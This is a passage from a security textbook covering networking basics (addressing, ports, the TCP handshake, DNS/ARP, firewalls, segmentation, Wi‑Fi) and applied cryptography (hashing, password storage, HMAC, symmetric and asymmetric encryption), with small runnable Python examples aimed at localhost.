Networks are described in **CIDR notation**: an address followed by a slash and the number of bits that identify the network. In `192.168.10.0/24`, the first 24 bits are the network and the last 8 bits number the hosts, giving 256 addresses. Dividing a network into smaller subnets is the basis of segmentation (Section 3.7). Python’s built-in `ipaddress` module does the arithmetic:

```python
import ipaddress

net = ipaddress.ip_network("192.168.10.0/24")
print("Network:   ", net.network_address)
print("Netmask:   ", net.netmask)
print("Broadcast: ", net.broadcast_address)
print("Usable hosts:", net.num_addresses - 2)

# Split the /24 into four /26 segments, one per department
for name, sub in zip(["staff", "servers", "guests", "cameras"], net.subnets(new_prefix=26)):
    hosts = list(sub.hosts())
    print(f"{name:8} {str(sub):18} {hosts[0]} - {hosts[-1]}")

for addr in ["10.4.2.1", "172.20.0.5", "192.168.1.7", "8.8.8.8", "127.0.0.1", "169.254.3.3"]:
    ip = ipaddress.ip_address(addr)
    kind = ("loopback" if ip.is_loopback else
            "link-local" if ip.is_link_local else
            "private" if ip.is_private else "public")
    print(f"{addr:12} {kind}")
```

Output:

```text
Network:    192.168.10.0
Netmask:    255.255.255.0
Broadcast:  192.168.10.255
Usable hosts: 254
staff    192.168.10.0/26    192.168.10.1 - 192.168.10.62
servers  192.168.10.64/26   192.168.10.65 - 192.168.10.126
guests   192.168.10.128/26  192.168.10.129 - 192.168.10.190
cameras  192.168.10.192/26  192.168.10.193 - 192.168.10.254
10.4.2.1     private
172.20.0.5   private
192.168.1.7  private
8.8.8.8      public
127.0.0.1    loopback
169.254.3.3  link-local
```

Two special ranges appear in the output. `127.0.0.0/8` is **loopback**: traffic to it never leaves the machine, which makes `127.0.0.1` the safe target for every hands-on example in this book. `169.254.0.0/16` is link-local, used when a device cannot get an address from the network. In cloud environments one link-local address, `169.254.169.254`, hosts the instance metadata service that hands out credentials to virtual machines, and Chapter 7 shows why attackers love it.

### 3.3 Ports and the services behind them

An IP address gets data to a machine; a **port number** (0 to 65535) gets it to the right program on that machine. A web server listens on port 443, a mail server on 25, an SSH server on 22. Ports below 1024 are “well known” and usually need administrator rights to open. Knowing the common ports lets you read firewall rules, scan results and logs at a glance.

| Port | Protocol | Service | Security note |
| --- | --- | --- | --- |
| 20, 21 | TCP | FTP file transfer | Sends passwords in plaintext. Replace with SFTP (over SSH) or HTTPS |
| 22 | TCP | SSH remote shell and SFTP | Encrypted, but a constant target for password guessing. Use keys, not passwords |
| 23 | TCP | Telnet remote shell | Plaintext. Should never be exposed; still found on old devices |
| 25 | TCP | SMTP mail between servers | Originally no authentication or encryption. Now protected by STARTTLS, SPF, DKIM and DMARC |
| 53 | UDP and TCP | DNS | Abused for amplification attacks and data exfiltration |
| 80 | TCP | HTTP | Plaintext web. Should only redirect to HTTPS |
| 123 | UDP | NTP time | Correct time matters for logs, certificates and authentication |
| 389 / 636 | TCP | LDAP / LDAP over TLS | Directory services such as Active Directory |
| 443 | TCP and UDP | HTTPS (UDP for HTTP/3 over QUIC) | The default for almost all web traffic |
| 445 | TCP | SMB Windows file sharing | Exploited by WannaCry. Never expose to the internet |
| 3306, 5432 | TCP | MySQL, PostgreSQL databases | Databases should not be reachable from the internet |
| 3389 | TCP | RDP Windows Remote Desktop | A top ransomware entry point when exposed |
| 6379, 27017, 9200 | TCP | Redis, MongoDB, Elasticsearch | Often deployed with no password; exposed instances leak data |

The security principle is simple: every open port is a door. Close what you do not need, and put the rest behind a firewall that allows only the people who should use them.

### 3.4 TCP, UDP and the three-way handshake

The transport layer offers two main protocols.

**UDP** (User Datagram Protocol) just sends packets, with no connection, no guarantee of delivery and no check that the sender’s address is real. It is fast and simple, used for DNS lookups, video calls, games and the QUIC protocol under HTTP/3. Because the source address is not verified, UDP is used in **amplification attacks**: an attacker sends small requests with a forged source address (the victim’s) to servers that send large replies, so the servers flood the victim. Chapter 10 returns to this.

**TCP** (Transmission Control Protocol) sets up a reliable, ordered connection before sending data, using a **three-way handshake**:

1. The client sends a segment with the **SYN** (synchronise) flag and a random starting sequence number.
2. The server, if a program is listening on that port, replies with **SYN-ACK**, acknowledging the client’s number and sending its own.
3. The client replies with **ACK**. The connection is established and data can flow.

If no program is listening, the server replies with a **RST** (reset) instead. If a firewall silently drops the SYN, the client hears nothing and eventually times out. Those three outcomes are exactly what a port scanner measures: a port is **open** (SYN-ACK), **closed** (RST) or **filtered** (no reply). Tools such as Nmap automate this for thousands of ports; the ethical hacking books in this library cover them in authorised labs.

The handshake itself can be attacked. In a **SYN flood**, an attacker sends huge numbers of SYNs from forged addresses and never completes the handshake, filling the server’s table of half-open connections. Modern systems defend with **SYN cookies**, which encode the connection state in the server’s sequence number so no table entry is needed until the final ACK arrives.

You can see the handshake’s result for yourself. This program tries to connect to a few ports on your own machine. `connect_ex` returns 0 only if the full handshake completed. Before running it, the author started a test web server on port 8080 with `python3 -m http.server 8080 --bind 127.0.0.1` in another terminal.

```python
"""Check which TCP ports are open on your OWN machine (127.0.0.1)."""
import socket

def is_open(host, port, timeout=0.5):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(timeout)
        return s.connect_ex((host, port)) == 0   # 0 means the handshake completed

for port in [22, 80, 443, 3306, 8080]:
    state = "open" if is_open("127.0.0.1", port) else "closed"
    print(f"127.0.0.1:{port:<5} {state}")
```

Output (with the test server running):

```text
127.0.0.1:22    closed
127.0.0.1:80    closed
127.0.0.1:443   closed
127.0.0.1:3306  closed
127.0.0.1:8080  open
```

Run this only against your own machine or a lab you control. Pointed at someone else’s address, even this tiny loop is a port scan, and the preface explains why that matters. On your own computer it is a useful audit: anything open that you did not expect deserves investigation. On Linux, `ss -tlnp` lists listening TCP ports and the programs behind them; on Windows, `netstat -ano` does the same.

### 3.5 Finding names: DNS and ARP

People use names; networks use addresses. Two protocols translate, and both were designed without security.

**DNS** (Domain Name System) turns names like `example.com` into IP addresses. Your computer asks a **recursive resolver** (usually run by your internet provider, your company or a public service), which asks the root servers, then the servers for `.com`, then the authoritative servers for `example.com`, and caches the answer for a time set by the record. DNS holds several record types that security work relies on:

| Record | Holds | Security relevance |
| --- | --- | --- |
| A / AAAA | IPv4 / IPv6 address for a name | Pointing a name at the attacker’s server is the goal of DNS hijacking |
| CNAME | An alias to another name | A CNAME pointing at a deleted cloud resource enables subdomain takeover |
| MX | Mail servers for the domain | Where email for the domain is delivered |
| TXT | Free text | Holds SPF and DMARC email policies and domain-ownership proofs |
| NS | The authoritative servers for the domain | Whoever controls these controls the whole domain |

Classic DNS sends questions and answers in plaintext over UDP, with no proof that an answer is genuine. That allows **DNS spoofing**, where an attacker on the network forges answers, and **cache poisoning**, where forged answers are planted in a resolver’s cache so that every user of that resolver is sent to the wrong address. Three defences exist. **DNSSEC** adds digital signatures so resolvers can verify that answers came from the real domain owner. **DNS over HTTPS (DoH)** and **DNS over TLS (DoT)** encrypt the conversation between your device and the resolver, hiding which sites you look up from anyone on the local network. Defenders also watch DNS closely, because malware often uses it to find its controllers or to smuggle data out in long, odd-looking queries.

**ARP** (Address Resolution Protocol) works on the local network. When a computer wants to send to `192.168.10.1`, it broadcasts “who has 192.168.10.1?” and the owner replies with its MAC address. Any device can reply, and computers believe whatever they hear. In **ARP spoofing**, an attacker on the same network tells everyone that the router’s IP address belongs to the attacker’s MAC address, so traffic flows through the attacker, who can read or change it: a classic **man-in-the-middle** position. Switches with dynamic ARP inspection prevent it, and encryption (Chapter 4) makes the intercepted traffic useless.

### 3.6 Plaintext is public: why encryption in transit matters

Anything sent without encryption can be read by every device on its path: the Wi-Fi access point, a compromised router, an ARP spoofer, the internet provider. To make this concrete, this small program acts as a web server and prints exactly the bytes a client sends it:

```python
"""Print exactly the bytes a client sends: what anyone on the path could read."""
import socket

with socket.create_server(("127.0.0.1", 9000)) as srv:
    conn, addr = srv.accept()
    with conn:
        data = conn.recv(4096)
        print(data.decode())
        conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
```

With it running in one terminal, a login form submission over plain HTTP from another:

```console
$ curl -s -A "curl/8" -d "username=rosa&password=Sunflower42" http://127.0.0.1:9000/login
ok
```

The listener prints:

```text
POST /login HTTP/1.1
Host: 127.0.0.1:9000
User-Agent: curl/8
Accept: */*
Content-Length: 34
Content-Type: application/x-www-form-urlencoded

username=rosa&password=Sunflower42
```

The username and password are right there. A packet-capture tool such as Wireshark or tcpdump, run by anyone on the path, would see the same thing. This is why plaintext protocols such as HTTP, Telnet, FTP and unencrypted email have been replaced by encrypted ones. Over HTTPS, an observer sees only that you connected to a particular server, roughly how much data moved and when; the request, the headers, the cookies and the password are encrypted by TLS, the subject of Section 4.6.

### 3.7 Network defences

#### Firewalls

A **firewall** decides which traffic may pass, based on rules. Firewalls come in several kinds.

- A **stateless packet filter** looks at each packet alone: source and destination address, port and protocol. It is fast but crude.
- A **stateful firewall** tracks connections, so it can allow replies to connections you started while blocking unsolicited inbound traffic. This is the baseline today, built into every operating system.
- A **next-generation firewall (NGFW)** also identifies applications and users, inspects content and can block known malicious sites.
- A **web application firewall (WAF)** sits in front of web applications and inspects HTTP requests for attacks such as injection. It is a useful extra layer, not a substitute for secure code.

Good rule sets follow the fail-safe principle from Chapter 2: deny everything, then allow only what is needed. Here is a complete host firewall for a small Linux web server, written for **nftables**, the standard Linux firewall framework:

```text
#!/usr/sbin/nft -f
# A default-deny host firewall for a small web server.
flush ruleset

table inet filter {
    chain input {
        type filter hook input priority 0; policy drop;   # deny by default

        iif "lo" accept                                    # local traffic
        ct state established,related accept                # replies to our own connections
        ct state invalid drop

        tcp dport { 80, 443 } accept                       # the website, from anywhere
        ip saddr 192.168.10.0/26 tcp dport 22 accept       # SSH only from the staff subnet
        icmp type echo-request limit rate 5/second accept  # allow ping, rate-limited
    }
    chain forward {
        type filter hook forward priority 0; policy drop;
    }
    chain output {
        type filter hook output priority 0; policy accept;
    }
}
```

Saved as `firewall.nft`, its syntax can be checked without applying it:

```console
$ nft -c -f firewall.nft && echo "syntax OK"
syntax OK
```

Read it line by line. The input policy is `drop`, so anything not explicitly allowed is discarded. Replies to connections the server itself made are allowed. The web ports are open to everyone, SSH only to the staff subnet from Section 3.2. The `inet` family means the rules apply to IPv4 and IPv6 alike, closing the IPv6 gap mentioned earlier. Applying a firewall to a remote server is a classic way to lock yourself out, so administrators test rules on a console connection or set a timer that reverts them.

One common misunderstanding: NAT on a home router hides internal addresses and blocks unsolicited inbound connections as a side effect, but it is not a security policy. It does nothing about malicious traffic your own devices start, such as malware calling home.

#### Segmentation

A **flat network**, where every device can reach every other, lets one infected laptop reach the payroll server, the cameras and the backups. **Network segmentation** divides it into zones with controlled paths between them. On a local network this is usually done with **VLANs** (virtual LANs), which split one physical switch into several isolated networks, and firewall rules between them. A **DMZ** (demilitarised zone) is a segment for servers that must be reachable from the internet, such as a public web server, kept separate from the internal network so that a compromised web server does not give direct access inside. **Microsegmentation** takes the idea further, applying rules between individual workloads, and is a common building block of zero trust.

#### VPNs

A **virtual private network (VPN)** creates an encrypted tunnel across an untrusted network. Site-to-site VPNs join offices. Remote-access VPNs connect staff to the company network. Common protocols are IPsec, WireGuard and TLS-based VPNs. A traditional VPN gives a connected user broad network access, which is exactly the implicit trust zero trust tries to remove, and VPN appliances themselves have been a favourite target for attackers because they face the internet and hold the keys to the network. Many organisations are moving to **zero trust network access (ZTNA)**, which grants a user access to specific applications rather than to the whole network. Consumer VPNs are a different thing: they hide your traffic from the local network and your provider, and show sites the VPN company’s address instead of yours, but they move trust to the VPN company rather than remove it.

#### Intrusion detection and prevention

An **intrusion detection system (IDS)** watches traffic or host activity and raises alerts on signs of attack, using signatures of known attacks and models of normal behaviour. An **intrusion prevention system (IPS)** sits inline and can block what it detects. Open-source examples are Suricata, Snort and Zeek. Network monitoring is a large topic in the companion book on defensive security; for now, remember that encryption cuts both ways. TLS stops attackers reading your traffic, and it also stops network sensors reading attackers’ traffic, which pushes detection towards endpoints and logs.

### 3.8 Wireless networks

Wi-Fi broadcasts through walls to anyone in range, so it needs strong encryption. **WPA2** has been the baseline since 2006, and **WPA3**, introduced in 2018, improves it in two important ways: it resists offline password guessing (in WPA2-Personal, an attacker who captures a login handshake can try passwords against it at leisure) and its Enhanced Open mode encrypts even open café networks. The older WEP and WPA standards are broken and should never be used. Enterprise networks use WPA2- or WPA3-Enterprise, where each user authenticates individually through a server rather than sharing one password.

The main wireless threats are **rogue access points** (unauthorised devices plugged into the company network), **evil twins** (an attacker’s access point with the same name as a legitimate one, to capture logins and traffic), and weak shared passwords. Practical defences: WPA3 or at least WPA2 with a long passphrase, a separate guest network that cannot reach internal devices, and treating every public network as hostile, which in practice means relying on TLS for everything.

### 3.9 Worked example: segmenting a small office network

Return to the bakery from Chapter 1, which has grown to a second shop and an office. Today everything sits on one network: two staff laptops, the point-of-sale terminals, a network storage box holding accounts and recipes, four security cameras, a smart thermostat, and a Wi-Fi network whose password is printed on the counter for customers.

The problem is clear once you think like an attacker. A customer on the Wi-Fi can reach the storage box. The cameras run firmware last updated in 2021, and if one is compromised it can reach the laptops. The point-of-sale terminals, which process card payments, share a network with everything, which also puts the whole network in scope for card-industry compliance audits (Chapter 11).

The redesign uses the four /26 subnets computed in Section 3.2, each on its own VLAN, with firewall rules between them:

| Segment | Subnet | Devices | May reach | May not reach |
| --- | --- | --- | --- | --- |
| Staff | 192.168.10.0/26 | Laptops | Internet; storage box | Cameras’ management pages except from one admin laptop |
| Servers and payments | 192.168.10.64/26 | Storage box; point-of-sale terminals | Payment processor; backup service | Guests, cameras; anything not explicitly needed |
| Guests | 192.168.10.128/26 | Customer devices | Internet only | Every internal segment; other guest devices (client isolation) |
| Cameras and IoT | 192.168.10.192/26 | Cameras; thermostat | The camera vendor’s cloud service | Everything else |

Now a compromised camera can talk only to its vendor; a malicious customer sees nothing but the internet; and the payment systems sit in a small, tightly controlled zone. The cost is a business-grade router and switch that support VLANs, and an afternoon of configuration. Defence in depth still applies: the laptops keep their own host firewalls, because segmentation reduces how far an attacker can move but does not stop a phished laptop from being compromised.

### Exercises

1. At which OSI layer does each of these operate: (a) a switch forwarding frames; (b) a router forwarding packets; (c) a web application firewall; (d) a TCP SYN flood; (e) ARP spoofing?
2. Using Python’s `ipaddress` module, write a program that splits `10.20.0.0/22` into eight equal subnets and prints the first and last usable host of each.
3. A scan of a company’s public IP address shows ports 22, 443, 3389 and 6379 open. For each, say what service is probably behind it and whether it should be reachable from the internet.
4. Explain the difference between a closed port and a filtered port, in terms of what the scanner receives.
5. Why does a UDP-based protocol lend itself to amplification attacks while TCP-based protocols mostly do not?
6. Explain how ARP spoofing places an attacker in the middle of a conversation, and why HTTPS still protects the victim’s password.
7. Modify the nftables rule set in Section 3.7 so the server also accepts PostgreSQL connections on port 5432, but only from the servers subnet `192.168.10.64/26`. Check the syntax with `nft -c` if you have nftables available.
8. A coffee shop wants free Wi-Fi for customers and a network for its card terminals and staff tablet. Describe a segmentation plan and the Wi-Fi security settings you would choose.

### Key takeaways

- Networks are layered; each layer has its own attacks, and encryption at one layer protects everything above it.
- Know private address ranges, CIDR notation and common ports well enough to read rules, scans and logs at a glance.
- TCP’s handshake explains port states and SYN floods; UDP’s lack of a handshake explains amplification attacks.
- DNS and ARP trust whatever they hear, which enables spoofing and man-in-the-middle attacks. DNSSEC, encrypted DNS and switch protections help, and TLS makes intercepted traffic useless.
- Plaintext protocols expose passwords to anyone on the path.
- Default-deny firewalls, segmentation, careful use of VPNs and modern Wi-Fi security limit both entry and movement.

## Chapter 4: Cryptography in practice

Cryptography is the mathematics of keeping secrets and proving facts in the presence of adversaries. It protects every web page you load, every message you send and every software update you install. This chapter explains the handful of building blocks practitioners use, shows each one working in a few lines of Python, and spends as much time on how cryptography fails in practice as on how it works, because real breaches almost never come from broken mathematics and almost always from broken use.

### 4.1 What cryptography can and cannot do

Cryptography provides four services, which map onto the properties from Chapter 2:

| Service | Property | Building block |
| --- | --- | --- |
| Keep data secret | Confidentiality | Encryption (symmetric and asymmetric) |
| Detect changes | Integrity | Hash functions, message authentication codes, authenticated encryption |
| Prove who sent something | Authenticity | Message authentication codes, digital signatures, certificates |
| Prevent denial | Non-repudiation | Digital signatures |

It cannot protect data on a compromised endpoint (malware on your laptop reads files after they are decrypted), protect keys that are stored carelessly, or fix a flawed design. A common saying puts it well: cryptography turns a large security problem into a small one, keeping the keys safe. Key management, not algorithms, is where most of the work and most of the failures lie.

One rule above all: **do not invent your own cryptography.** Use well-reviewed algorithms through well-maintained libraries, with their safe defaults. Every example in this chapter does exactly that.

### 4.2 Hash functions

A **cryptographic hash function** takes input of any size and produces a fixed-size output, the **digest** or hash, such that:

- the same input always gives the same digest;
- it is infeasible to find an input that produces a given digest (**preimage resistance**);
- it is infeasible to find two different inputs with the same digest (**collision resistance**);
- a tiny change to the input changes the digest completely (the **avalanche effect**).

Hashing is one-way. There is no key and no way to “decrypt” a hash. That makes it a fingerprint, not a lock.

```python
import hashlib

for text in ["hello", "hello!", "Hello"]:
    digest = hashlib.sha256(text.encode()).hexdigest()
    print(f"{text!r:9} {digest}")

print(hashlib.sha256(b"a" * 1_000_000).hexdigest()[:16], "(1 MB of 'a', first 16 hex digits)")
print("digest length:", hashlib.sha256().digest_size * 8, "bits")
```

Output:

```text
'hello'   2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
'hello!'  ce06092fb948d9ffac7d1a376e404b26b7575bcc11ee05a4615fef4fec3a308b
'Hello'   185f8db32271fe25f561a6fc938b2e264306ec304eda518007d1764826381969
cdc76e5c9914fb92 (1 MB of 'a', first 16 hex digits)
digest length: 256 bits
```

Adding one character or changing one capital letter produces an unrelated digest, and a megabyte of input still yields 256 bits.

The current workhorses are **SHA-256** and the rest of the SHA-2 family, and **SHA-3**. **MD5** and **SHA-1** are broken: researchers have produced practical collisions for both (for SHA-1, the SHAttered attack of 2017 produced two different PDF files with the same hash). They must not be used where an attacker could benefit from a collision, such as certificates or signatures, although you will still see MD5 used as a quick non-security checksum.

The most everyday use of hashing is checking that a file has not changed, for instance after downloading software:

```console
$ echo "Quarterly accounts v3" > report.txt
$ sha256sum report.txt
c01402e0d7fe4a2459d95f611aef9a76c4c99f830a2933f37fedec793ada9012  report.txt
$ sha256sum report.txt > report.txt.sha256
$ sha256sum -c report.txt.sha256
report.txt: OK
$ echo "Quarterly accounts v4" > report.txt
$ sha256sum -c report.txt.sha256
report.txt: FAILED
sha256sum: WARNING: 1 computed checksum did NOT match
```

A checksum detects accidental corruption and tampering, but only if you get the expected checksum from a trusted place. If an attacker can replace the download, they can usually replace the checksum on the same web page too. That is why software publishers sign their releases (Section 4.6).

### 4.3 Storing passwords

A system that checks passwords must store something to check them against. Storing the passwords themselves is indefensible: one database leak exposes every user, and since people reuse passwords, every user’s other accounts too. Encrypting them is little better, because the key sits on the same server. The right answer is to store a hash, but not a plain fast hash.

The problem with a fast hash such as SHA-256 is that it is fast. An attacker who steals the hash database can try billions of guesses per second on graphics cards, working through dictionaries of common passwords and every password leaked in past breaches. A second problem is that identical passwords produce identical hashes, so one cracked hash reveals every user with the same password, and attackers can precompute huge tables of hashes for common passwords, called **rainbow tables**.

The solution has two parts. A **salt** is a random value, unique per user, stored alongside the hash and mixed into it, so identical passwords produce different hashes and precomputed tables are useless. A **password hashing function** is deliberately slow and, in modern designs, needs a lot of memory, so each guess is expensive even on specialised hardware. The recommended functions are **Argon2id** (winner of the 2015 Password Hashing Competition), **scrypt**, **bcrypt** and, where standards compliance requires it, **PBKDF2** with a high iteration count. The OWASP Password Storage Cheat Sheet gives current settings for each.

This program shows the difference on one CPU core:

```python
"""Why passwords need a slow, salted hash: compare SHA-256 with Argon2id."""
import hashlib, time
from argon2 import PasswordHasher
from argon2.exceptions import VerifyMismatchError

# 1. A fast hash: how many guesses per second could an attacker try?
start = time.perf_counter()
for i in range(200_000):
    hashlib.sha256(f"guess{i}".encode()).digest()
rate = 200_000 / (time.perf_counter() - start)
print(f"SHA-256: about {rate:,.0f} guesses per second on one CPU core")

# 2. Unsalted hashes: identical passwords give identical hashes
for user, pw in [("ana", "Summer2026!"), ("ben", "Summer2026!")]:
    print(user, hashlib.sha256(pw.encode()).hexdigest()[:24], "...")

# 3. Argon2id: salted, slow and memory-hard
ph = PasswordHasher()          # library defaults follow RFC 9106 guidance
start = time.perf_counter()
h1 = ph.hash("Summer2026!")
elapsed = time.perf_counter() - start
h2 = ph.hash("Summer2026!")
print(f"Argon2id: {elapsed * 1000:.0f} ms per hash, about {1 / elapsed:,.0f} guesses per second")
print("hash 1:", h1)
print("hash 2:", h2)
print("same password, different hashes:", h1 != h2)

print("correct password verifies:", ph.verify(h1, "Summer2026!"))
try:
    ph.verify(h1, "summer2026!")
except VerifyMismatchError:
    print("wrong password rejected")
```

Output (timings, salts and hashes will differ on your machine):

```text
SHA-256: about 1,645,694 guesses per second on one CPU core
ana a5c95e887dbf1c0a49fd01bc ...
ben a5c95e887dbf1c0a49fd01bc ...
Argon2id: 69 ms per hash, about 14 guesses per second
hash 1: $argon2id$v=19$m=65536,t=3,p=4$Fmrdpj9VkuBzcgV2taouDg$z+YcUY/brDMBeAQ7XKUNFG8Zr63ylJsoLbgnwNfzPU8
hash 2: $argon2id$v=19$m=65536,t=3,p=4$X+ZMMi0M/089saqxDawUmA$PBiurCyKZJWT09zch12OcnGj3hasaLwJhFrbx+oId9k
same password, different hashes: True
correct password verifies: True
wrong password rejected
```

One core of a laptop manages about 1.6 million SHA-256 guesses a second, and a graphics card manages thousands of times more. Argon2id cuts the same core to about 14 guesses a second, and its 64 MiB memory requirement (`m=65536` in kibibytes) stops graphics cards running thousands of guesses in parallel cheaply. The stored string records everything needed to verify later: the algorithm, its version, the cost settings, the salt and the hash. That format also lets a system raise the cost settings over the years and rehash each password the next time its owner logs in.

The slow hash buys time; it does not make a weak password strong. `Summer2026!` would still fall quickly to a dictionary attack because it follows a pattern every cracking tool tries early. Chapter 5 covers what makes a password strong and why passkeys are replacing passwords altogether.

### 4.4 Message authentication codes

A hash proves a file matches a known fingerprint, but anyone can compute a hash. To prove a message came from someone who knows a secret, use a **message authentication code (MAC)**: a short tag computed from the message and a secret key. The most widely used is **HMAC**, built on a hash function. Payment processors use HMAC to sign the notifications (webhooks) they send to shops, so a shop can tell a genuine “order paid” message from a forgery.

```python
"""HMAC: a keyed hash that proves a message came from someone holding the key."""
import hmac, hashlib

key = b"shared-secret-between-shop-and-processor"
msg = b'{"order": 1042, "amount": "18.50", "status": "paid"}'

tag = hmac.new(key, msg, hashlib.sha256).hexdigest()
print("tag:", tag)

def is_authentic(message, received_tag):
    expected = hmac.new(key, message, hashlib.sha256).hexdigest()
    return hmac.compare_digest(expected, received_tag)   # constant-time comparison

print("genuine message:", is_authentic(msg, tag))
forged = msg.replace(b"18.50", b"0.01")
print("altered amount: ", is_authentic(forged, tag))
```

Output:

```text
tag: be7b2cf43ca507038a73d7c5b99963a36df6b27d86460499250f02c47318d644
genuine message: True
altered amount:  False
```

Note `hmac.compare_digest`. An ordinary `==` comparison stops at the first differing character, so it returns slightly faster for a guess that is wrong early than for one that is wrong late. With enough measurements an attacker can use those tiny timing differences to recover a valid tag one character at a time. A constant-time comparison always takes the same time. This is an example of a **side-channel attack**, which extracts secrets from how a system behaves (time, power, sound, error messages) rather than from what it outputs.

### 4.5 Symmetric encryption

**Symmetric encryption** uses one secret key to encrypt and to decrypt. It is fast and is used for nearly all bulk encryption: disks, files, databases and network traffic once a connection is set up. The standard algorithm is **AES** (Advanced Encryption Standard), chosen by NIST in 2001, with 128- or 256-bit keys. Its main alternative is **ChaCha20**, which is fast on devices without AES hardware support. Both are considered secure; a 128-bit key cannot be found by trying every possibility with any foreseeable technology.

AES on its own encrypts one 16-byte block. To encrypt longer messages it is used in a **mode of operation**, and the choice of mode matters enormously. The simplest mode, **ECB** (electronic codebook), encrypts every block separately with the same key, so identical plaintext blocks give identical ciphertext blocks:

```python
"""Why ECB mode leaks patterns: identical blocks encrypt identically."""
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

key = bytes(range(32))              # a fixed demo key so the output is repeatable
block = b"PAY ROSA 100 GBP"         # exactly 16 bytes, one AES block
plaintext = block * 3

ecb = Cipher(algorithms.AES(key), modes.ECB()).encryptor()
ct = ecb.update(plaintext) + ecb.finalize()
for i in range(0, len(ct), 16):
    print("ECB block", i // 16, ct[i:i + 16].hex())

cbc = Cipher(algorithms.AES(key), modes.CBC(bytes(16))).encryptor()
ct = cbc.update(plaintext) + cbc.finalize()
for i in range(0, len(ct), 16):
    print("CBC block", i // 16, ct[i:i + 16].hex())
```

Output:

```text
ECB block 0 ab8317cc9c6b4340dbc3e335ee8b8a4e
ECB block 1 ab8317cc9c6b4340dbc3e335ee8b8a4e
ECB block 2 ab8317cc9c6b4340dbc3e335ee8b8a4e
CBC block 0 ab8317cc9c6b4340dbc3e335ee8b8a4e
CBC block 1 87658df618b0db0b650892e659cd60f8
CBC block 2 d30ed969a68a464a472d635f8d549476
```

In ECB the repetition shows straight through the encryption. Encrypt a picture in ECB and its outline remains visible; this is the famous “ECB penguin”. CBC mode chains each block to the previous one, so repeats disappear, but notice that its first block equals ECB’s. That is because this demo used an all-zero **initialisation vector (IV)**, the value mixed into the first block. A fixed IV makes the same message encrypt the same way every time, leaking when messages repeat, so real IVs must be random.

The modern answer is **authenticated encryption with associated data (AEAD)**, which encrypts and detects tampering in one step. The standard choices are **AES-GCM** and **ChaCha20-Poly1305**. They take a key, a **nonce** (a number used once) and optional associated data that is authenticated but not encrypted, such as a record ID:

```python
"""Authenticated encryption with AES-256-GCM."""
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.exceptions import InvalidTag

key = AESGCM.generate_key(bit_length=256)   # 32 random bytes; keep secret
aes = AESGCM(key)

message = b"Transfer 250 GBP to account 12345678"
header = b"invoice-2291"                    # authenticated but not encrypted
nonce = os.urandom(12)                      # must never repeat with the same key

ciphertext = aes.encrypt(nonce, message, header)
print("ciphertext + tag:", len(ciphertext), "bytes for a", len(message), "byte message")
print("decrypted:", aes.decrypt(nonce, ciphertext, header).decode())

# An attacker flips one bit of the ciphertext in transit...
tampered = bytearray(ciphertext)
tampered[10] ^= 0x01
try:
    aes.decrypt(nonce, bytes(tampered), header)
except InvalidTag:
    print("tampered ciphertext rejected")

# ...or changes the header
try:
    aes.decrypt(nonce, ciphertext, b"invoice-2292")
except InvalidTag:
    print("tampered header rejected")
```

Output:

```text
ciphertext + tag: 52 bytes for a 36 byte message
decrypted: Transfer 250 GBP to account 12345678
tampered ciphertext rejected
tampered header rejected
```

The ciphertext is 16 bytes longer than the message: that is the authentication tag. Without authentication, an attacker who cannot read a message can sometimes still change it in useful ways, for instance flipping bits to alter an amount. AEAD makes any change detectable.

GCM has one sharp edge: **never reuse a nonce with the same key**. Doing so lets an attacker recover the XOR of the two plaintexts and forge messages. Random 96-bit nonces are safe for a very large number of messages per key, but systems encrypting billions of messages need counters or key rotation. Misuse-resistant variants such as AES-GCM-SIV exist for cases where nonce uniqueness is hard to guarantee.

### 4.6 Asymmetric cryptography

Symmetric encryption has a chicken-and-egg problem: how do two parties who have never met agree on a secret key over a network someone else is watching? **Asymmetric** (public-key) cryptography, invented in the 1970s, solves it. Each party has a key pair: a **private key** kept secret and a mathematically linked **public key** that can be shared with the world. What one key does, only the other can undo or check.

The main families are **RSA**, based on the difficulty of factoring large numbers (2048-bit keys are the minimum today, 3072 or more for long-term use), and **elliptic-curve cryptography (ECC)**, which gives equivalent security with much smaller keys: a 256-bit curve key is roughly as strong as a 3072-bit RSA key. Widely used curves and schemes include P-256, X25519 for key agreement and Ed25519 for signatures.

Asymmetric cryptography is slow, so it is used for three jobs, and symmetric encryption does the bulk work.

**Key agreement.** Two parties each generate a key pair, exchange public keys, and each combines their own private key with the other’s public key. Both arrive at the same shared secret, which an eavesdropper who saw only the public keys cannot compute. This is the **Diffie-Hellman** idea from 1976, today usually done with elliptic curves:

```python
"""Key agreement with X25519: two parties derive the same secret over an open channel."""
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes

alice = X25519PrivateKey.generate()
bob = X25519PrivateKey.generate()

# Each side sends only its PUBLIC key across the network.
alice_shared = alice.exchange(bob.public_key())
bob_shared = bob.exchange(alice.public_key())
print("shared secrets match:", alice_shared == bob_shared)

# Turn the raw shared secret into an encryption key with a key-derivation function.
key = HKDF(algorithm=hashes.SHA256(), length=32, salt=None,
           info=b"demo session key").derive(alice_shared)
print("derived key length:", len(key) * 8, "bits")
```

Output:

```text
shared secrets match: True
derived key length: 256 bits
```

**Digital signatures.** The owner signs data with their private key; anyone can verify the signature with the public key. A valid signature proves the data was signed by the private key’s holder and has not changed since. Signatures protect software updates, code, documents, certificates and many login systems.

```python
"""Digital signatures with Ed25519: sign with the private key, verify with the public key."""
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives import serialization
from cryptography.exceptions import InvalidSignature

private_key = Ed25519PrivateKey.generate()      # the publisher keeps this secret
public_key = private_key.public_key()           # anyone may have this

release = b"bakery-app-2.4.1.zip contents ..."
signature = private_key.sign(release)
print("signature:", len(signature), "bytes")
print("public key:", public_key.public_bytes(
    serialization.Encoding.Raw, serialization.PublicFormat.Raw).hex())

public_key.verify(signature, release)           # raises if invalid
print("genuine release verifies")

try:
    public_key.verify(signature, release + b" plus malware")
except InvalidSignature:
    print("modified release rejected")
```

Output (your key will differ):

```text
signature: 64 bytes
public key: 3a4121a6872cc53e3b359d1773c8ef2db54e0139ec653b669a87e4ed195ed882
genuine release verifies
modified release rejected
```

